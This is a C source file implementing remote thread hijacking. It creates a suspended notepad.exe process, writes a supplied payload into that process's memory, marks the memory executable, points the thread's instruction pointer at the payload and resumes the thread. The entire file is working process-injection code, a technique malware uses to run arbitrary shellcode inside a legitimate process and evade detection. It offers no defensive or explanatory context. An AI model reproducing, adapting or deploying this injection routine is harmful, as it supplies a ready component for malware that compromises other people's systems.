#include "ThreadHijacking.h"

BOOLEAN
CreateSuspendedProcess
(
	_In_ LPCWSTR ProcessPath,
	_Out_ HANDLE* ProcessHandle,
	_Out_ HANDLE* ThreadHandle
)
{

	STARTUPINFOW		si = { 0 };
	PROCESS_INFORMATION pi = { 0 };

	RtlSecureZeroMemory(&si, sizeof(STARTUPINFOW));
	RtlSecureZeroMemory(&pi, sizeof(PROCESS_INFORMATION));
	si.cb = sizeof(STARTUPINFOW);

	if (!CreateProcessW(ProcessPath, NULL, NULL, NULL, FALSE, CREATE_SUSPENDED, NULL, NULL, &si, &pi))
	{
		PRINT_ERROR("CreateProcessW");
		return FALSE;
	}

	*ProcessHandle = pi.hProcess;
	*ThreadHandle = pi.hThread;

	return TRUE;

}

BOOLEAN
RemoteThreadHijacking
(
	_In_ PVOID Payload,
	_In_ SIZE_T PayloadSize
)
{

	BOOLEAN	State			= TRUE;

	HANDLE	ThreadHandle	= NULL;
	HANDLE	ProcessHandle	= NULL;
	PVOID	PayloadBuffer	= NULL;

	DWORD	OldProtection	= 0;
	DWORD	ProcessId		= 0;
	SIZE_T	BytesWritten	= 0;

	CONTEXT	ThreadContext	= { .ContextFlags = CONTEXT_FULL };

	if (!CreateSuspendedProcess(L"C:\\Windows\\System32\\notepad.exe", &ProcessHandle, &ThreadHandle))
	{
		PRINT_ERROR("CreateSuspendedProcess");
		State = FALSE; goto _END_FUNC;
	}

	if ((PayloadBuffer = VirtualAllocEx(ProcessHandle, NULL, PayloadSize, (MEM_COMMIT | MEM_RESERVE), PAGE_READWRITE)) == NULL)
	{
		PRINT_ERROR("VirtualAllocEx");
		State = FALSE; goto _END_FUNC;
	}

	INFO("[0x%p] Payload Buffer", PayloadBuffer);

	if (!WriteProcessMemory(ProcessHandle, PayloadBuffer, Payload, PayloadSize, &BytesWritten))
	{
		PRINT_ERROR("WriteProcessMemory");
		State = FALSE; goto _END_FUNC;
	}

	INFO("Wrote Payload @ --> [0x%p]", Payload);

	if (!VirtualProtectEx(ProcessHandle, PayloadBuffer, PayloadSize, PAGE_EXECUTE_READ, &OldProtection))
	{
		PRINT_ERROR("VirtualProtectEx");
		State = FALSE; goto _END_FUNC;
	}

	if (!GetThreadContext(ThreadHandle, &ThreadContext))
	{
		PRINT_ERROR("GetThreadContext");
		State = FALSE; goto _END_FUNC;
	}

	ThreadContext.Rip = (DWORD64)PayloadBuffer;

	if (!SetThreadContext(ThreadHandle, &ThreadContext))
	{
		PRINT_ERROR("SetThreadContext");
		State = FALSE; goto _END_FUNC;
	}

	INFO("Waiting...");

	ResumeThread(ThreadHandle);
	WaitForSingleObject(ThreadHandle, 5000);

	OKAY("Done!");

_END_FUNC:

	if (ProcessHandle != NULL && ProcessHandle != INVALID_HANDLE_VALUE)
		CloseHandle(ProcessHandle);

	if (ThreadHandle != NULL && ThreadHandle != INVALID_HANDLE_VALUE)
		CloseHandle(ThreadHandle);

	if (PayloadBuffer != NULL)
		VirtualFree(PayloadBuffer, 0, MEM_RELEASE);

	return State;

}